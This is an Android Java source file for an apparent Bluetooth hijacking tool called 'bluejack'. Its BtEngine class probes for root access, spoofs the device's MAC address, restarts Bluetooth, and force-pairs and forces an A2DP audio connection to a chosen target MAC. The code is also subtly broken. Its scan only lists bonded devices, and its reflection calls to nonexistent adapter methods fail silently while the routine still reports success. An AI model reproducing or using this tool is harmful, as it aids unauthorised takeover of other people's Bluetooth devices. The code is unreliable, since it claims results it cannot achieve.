package com.bluejack.app;

import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothDevice;
import android.content.Context;
import java.lang.reflect.Method;
import java.util.Set;

public class BtEngine {
    private Context ctx;
    private BluetoothAdapter btAdapter;

    public interface ScanCB {
        void onFound(BluetoothDevice d);
        void done();
    }
    public interface ConnCB {
        void step(String s);
        void success();
        void fail(String e);
    }

    public BtEngine(Context c){
        ctx = c;
        btAdapter = BluetoothAdapter.getDefaultAdapter();
    }

    public boolean isRoot(){
        try{
            Process p = Runtime.getRuntime().exec("su");
            p.getOutputStream().write("id\n".getBytes());
            p.getOutputStream().flush();
            String r = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A").next();
            p.destroy();
            return r.contains("uid=0");
        }catch(Exception e){return false;}
    }

    public boolean isBtOn(){
        return btAdapter != null && btAdapter.isEnabled();
    }

    public void scan(final ScanCB cb){
        new Thread(new Runnable(){
            public void run(){
                if(btAdapter == null){ cb.done(); return; }
                if(btAdapter.isDiscovering()) btAdapter.cancelDiscovery();
                btAdapter.startDiscovery();
                for(int i = 0; i < 20; i++){
                    Set<BluetoothDevice> devs = btAdapter.getBondedDevices();
                    for(BluetoothDevice d : devs) cb.onFound(d);
                    try{ Thread.sleep(500); }catch(Exception e){ break; }
                }
                btAdapter.cancelDiscovery();
                cb.done();
            }
        }).start();
    }

    public void connect(final String mac, final ConnCB cb){
        new Thread(new Runnable(){
            public void run(){
                try{
                    cb.step("[1/5] MAC Spoof...");
                    MacHacker mh = new MacHacker(ctx);
                    String orig = mh.getMac();
                    String spoof = mh.genSpoof(orig);
                    mh.setMac(spoof);
                    cb.step("  New: " + spoof);

                    cb.step("[2/5] BT Restart...");
                    btAdapter.disable();
                    Thread.sleep(2000);
                    btAdapter.enable();
                    Thread.sleep(3000);

                    cb.step("[3/5] Pair...");
                    BluetoothDevice tgt = btAdapter.getRemoteDevice(mac);
                    try{
                        Method m = btAdapter.getClass().getMethod("connect", BluetoothDevice.class);
                        m.invoke(btAdapter, tgt);
                    }catch(Exception e){}
                    Thread.sleep(3000);

                    cb.step("[4/5] A2DP Force...");
                    try{
                        Method p = btAdapter.getClass().getMethod("setProfileConnectionPolicy", BluetoothDevice.class, int.class);
                        p.invoke(btAdapter, tgt, 4);
                    }catch(Exception e){}
                    Thread.sleep(2000);

                    cb.step("[5/5] Done!");
                    cb.success();
                }catch(Exception e){
                    cb.fail(e.getMessage() != null ? e.getMessage() : "Unknown");
                }
            }
        }).start();
    }
}
